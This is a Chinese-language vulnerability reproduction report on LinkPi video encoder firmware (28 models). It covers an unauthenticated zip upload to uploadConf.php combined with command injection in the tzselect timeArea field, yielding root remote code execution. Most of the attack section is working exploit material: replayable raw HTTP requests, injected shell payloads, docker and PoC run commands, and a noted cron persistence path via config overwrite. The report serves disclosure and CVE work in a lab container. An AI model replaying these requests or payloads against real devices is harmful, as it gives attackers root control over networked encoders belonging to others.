# VULN-uploadconf-tzselect-rce —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：`uploadConf.php` 未认证 zip 上传 + `tzselect` 命令注入（root RCE）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-uploadconf-tzselect-rce.py`、`evidence/VULN-uploadconf-tzselect-rce.pcap` 取自该机型
- **证据**：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧，sha256 `5fc702adb95aee45c7f24fda8bda0997c7d13485d4e23fc606b6c148cfb95ab8`，nonce `RV-65ce2f1787beb047586256d7`）；`poc/VULN-uploadconf-tzselect-rce.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T01:53:17Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:34:03Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:33:00Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:43:37Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-19T15:19:54Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:35Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:10:45Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T01:24:11Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; source 192.168.65.1 |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:07:50Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:11:44Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:47Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:23:15Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:19Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:28:30Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:20:50Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:56:24Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:18:29Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; source 192.168.65.1 |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:56Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1 |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:03:49Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:34Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T01:35:34Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(audio) groups=0(audio)'; container-side source 192.168.65.1 |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:40:04Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:42Z | 76 | GET /config/rce_conf.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1 |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/upd/uploadConf.php` + `/link/shell/util/tzselect`（或同类脚本）
- 根因：
  - `uploadConf.php` 未鉴权即接受 zip 上传并解到 `/link/config/`；随后用请求里的 `timeZone` 等参数调用 tzselect 脚本（命令拼接），未转义。
  - zip 内容可覆盖 `/link/config/` 下任意文件。
- 触发：未认证 `POST /link/upd/uploadConf.php` 上传含 `misc/timezone/tzselect.json`（或注入字段）的 zip + 注入参数 → `GET /config/rce_conf.txt` 读回 `uid=0(root)`。
- 可观察现象（实测）：
  - `uploadConf.php` 返回 `{"isSuccess":true}`；`GET /config/rce_conf.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧，sha256 `5fc702adb95aee45c7f24fda8bda0997c7d13485d4e23fc606b6c148cfb95ab8`）、`poc/VULN-uploadconf-tzselect-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`/link/update` 0777、`/link/config` 0775，出厂即存在；busybox `unzip` 可用）。触发条件：访问 Web 端口 80。
- 顺带影响（同一端点，未单独出条目）：未认证覆盖 `/link/config/` 下任意文件（zip 内容直接解到 `/link/config/`）；zip 内若含 `auto/root.cron` 会被 `cp -a` 到 `/var/spool/cron/crontabs/root`（容器内 crond 未启动，该持久化路径未实测）。
- busybox `unzip` 是否允许 `../` 越界未测（本次只用包内 `misc/timezone/tzselect.json` 正路径）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadconf-tzselect-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadconf-tzselect-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rce_conf.txt` | 404 | 153 |
| 30 | `POST /link/upd/uploadConf.php` | 200 |  |
| 43 | `GET /config/rce_conf.txt` | 200 | 51 |
| 56 | `POST /link/upd/uploadConf.php` | 200 |  |
| 69 | `GET /config/rce_src.txt` | 200 | 2700 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5c3df7908d7ac363fe9a960e2134f6dd; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce_conf.txt` → 404

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadConf.php`（multipart，configs.zip 里 `misc/timezone/tzselect.json` 的 `timeArea` 注入）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 409
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln85c29ccc22b1418b9e0aa040a32fd71b
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close

<body 构造（multipart/form-data；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="file"; filename="configs.zip"
Content-Type: application/zip

<configs.zip 内容（zipfile ZIP_DEFLATED）：唯一成员 misc/timezone/tzselect.json
  {"timeArea": "x; id > /link/config/rce_conf.txt; #", "timeCity": "y"}>
------vuln<bnd>--
（完整 409 字节原始 body 见 evidence/VULN-uploadconf-tzselect-rce.pcap；
 zip 由 poc 的 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 4 步：读回：`GET /config/rce_conf.txt` → `uid=0(root)`

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：再上传一次（`timeArea` 写 `/proc/net/tcp` 到 `rce_src.txt`）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 425
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulne0c2a35e912a43c498fa977b6e82da76
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close

<body 构造（multipart/form-data）> —— 与上一步同结构，仅 timeArea 换成
  "x; cat /proc/net/tcp > /link/config/rce_src.txt; #"
（完整 425 字节原始 body 见抓包；zip 由 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 6 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-65ce2f1787beb047586256d7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 050011AC:0050 0141A8C0:E77D 01 00000000:00000000 00:00000000 00000000     0        0 454852743 1 000000006f8b6e2b 20 4 30 10 -1
  14: 0100007F:2328 0100007F:E74A 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-uploadconf-tzselect-rce.pcap`：**76 帧**；sha256 `5fc702adb95aee45c7f24fda8bda0997c7d13485d4e23fc606b6c148cfb95ab8`
- nonce：`RV-65ce2f1787beb047586256d7`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57887`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rce_conf.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/upd/uploadConf.php unauthenticated archive upload accepted: HTTP 200 body='{"isSuccess":true}'` |
| PASS | `readback: GET /config/rce_conf.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 59261)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- zip 内 `../` 越界。
- `auto/root.cron` 持久化路径。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-uploadconf-tzselect-rce.md`
